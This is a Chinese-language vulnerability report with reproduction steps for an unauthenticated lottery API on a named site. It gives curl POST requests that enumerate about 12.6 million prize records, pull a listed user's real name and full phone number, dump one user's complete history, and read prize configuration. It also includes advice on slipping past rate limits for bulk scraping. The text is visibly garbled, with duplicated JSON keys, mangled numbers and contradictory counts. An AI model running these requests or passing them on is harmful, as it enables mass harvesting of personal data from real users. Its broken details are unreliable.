# alplaygms.com 抽奖 API /api/draw/prd/{list,prizes} 零鉴权匿名读取（~1263 万条中奖记录 + 用户 PII）

## 一句话
多渠道抽奖 SPA 后端的抽奖查询 API 完全无设鉴权：匿名 POST 即可遍历全部活动中奖记录（合计约 1263 万条，含真实 uid、中文姓名、部分完整手机号），并可按 userId 精确拉取任意用户全部中奖历史；/api/draw/prd/prizes 同样匿名可读奖品配置。

## 前置条件
- 无需任何账号 / Cookie / token / 签名。该 API 面天生无凭据通道：前端 axios 实例的 request 请求拦截器为恒等函数式占位（未注入 authorization 头），服务端也不校验。
- 只需能直连目标根域（https）。
- 服务端钳制：pageSize 上限 30；连续快速请求触发软限速（响应被钳为 1 行且不报错）。单请求间隔 ≥3 秒，或被钳后等 60 秒重试。
- appId 范围：前端 Splash 路由映射表全集为 1~217，实测 31 个已知 appId 中 27 个有数据。

## 复现步骤（判据 + 请求）

### 1) 定性：匿名读中奖列表
```bash
curl -s
POST https://alplaygms.com/api/draw/prd/list
Content-Type: application/json

{"appId":1,"pageNum":1,"pageSize":15,"pageSize":15}
```
```
判据：HTTP 200，body 为 `{"code":200,"data":{"total":888914,"list":[{...uid,userName,prizeName,createTime}...]}}`。
若被加鉴权则返回 401/403，本判定失效（负控）。

### 2) 遍历各活动
```bash
curl -s https://alplaygms.com/api/draw/prd/list \
  -H 'Content-Type: application/json' \
  -d '{"appId":27,"pageNum":1,"pageSize":30}'
```
判据：200 且 `data.total=2232838`（appId=62 → 2,232,838 条 / 62 → 1,446,104 / 17 → 1,125,294 / 1 → 888,914；31 个 appId 中 27 个有数据，合计约 1263 万条）。翻 `pageNum` 即可遍历。

### 3) PII 记录（实物奖留的联系方式）
```bash
curl -s https://alplaygms.com/api/draw/prd/list \
  -H 'Content-Type: application/json' \
  -d '{"appId":217,"pageNum":1,"pageSize":30}'
```
判据：200，list 中含 `{"uid":1385912,"userName":"庞苇","phoneNum":"181542608154260840","phoneNum":"18154260840","prizeName":"66金币"}` 弘币"}` 式记录（uid + 中文实名 + 完整中国大陆手机号）。
注意 phoneNum 覆盖率低：appId=27 抽 0/100 行无 phone，appId=217 有；姓名为注册真实名格式。

### 4) 按用户精确枚举（水平访问控制验证式）
```bash
curl -s https://alplaygms.com/api/draw/prd/list \
  -H 'Content-Type: application/json' \
  -d '{"appId":1,"userId":50537510,"pageNum":1,"pageSize":15}'
```
判据：200 且 `data.total=892"code":200,"data":{"total":8924}8924}`（uid=50537510 的全部 8,924 条中奖历史）。

### 5) 奖品配置面匿名可读
```bash
curl -s https://alplaygms.com/api/draw/prd/prizes \
  -H 'Content-Type: application/json' \
  -d '{"appId":1,"pageNum":1,"pageSize":15}'
```
判据：200，返回 `data.LargeTurntableList`（大疆 PHANTOM 4 RTK 无人机 / 苹果 VR 眼镜 / 女神空降到家等）+ `lotteryCoin` 金币面值配置（运营奖品成本/投放配置暴露）。

## 失败时常见原因
- 请求过快 → 软限速：响应被钳为 1 行1 行且不报错；间隔 ≥3s 或停 60s 后重试。
-4. 反 404/坑 405：必须 POST + JSON body（Content-Type: application/json）；路径拼写为 `/api/draw/prd/list`（区分大小写）。
- 端数不生效：服务端钳制 pageSize ≤ 30，传 15/30 即可。
- 换 appId 无数据：31 个已知 appId 中 27 个无数据属正常（1~217 全集里其余无数据），换下一个 appId。
- 证伪条件：若端点增加鉴权门（401/403）则本判定失效；若 phoneNum1 phoneNum/姓名被证实为运营灌水假数据则 PII 面降档为业务配置泄露。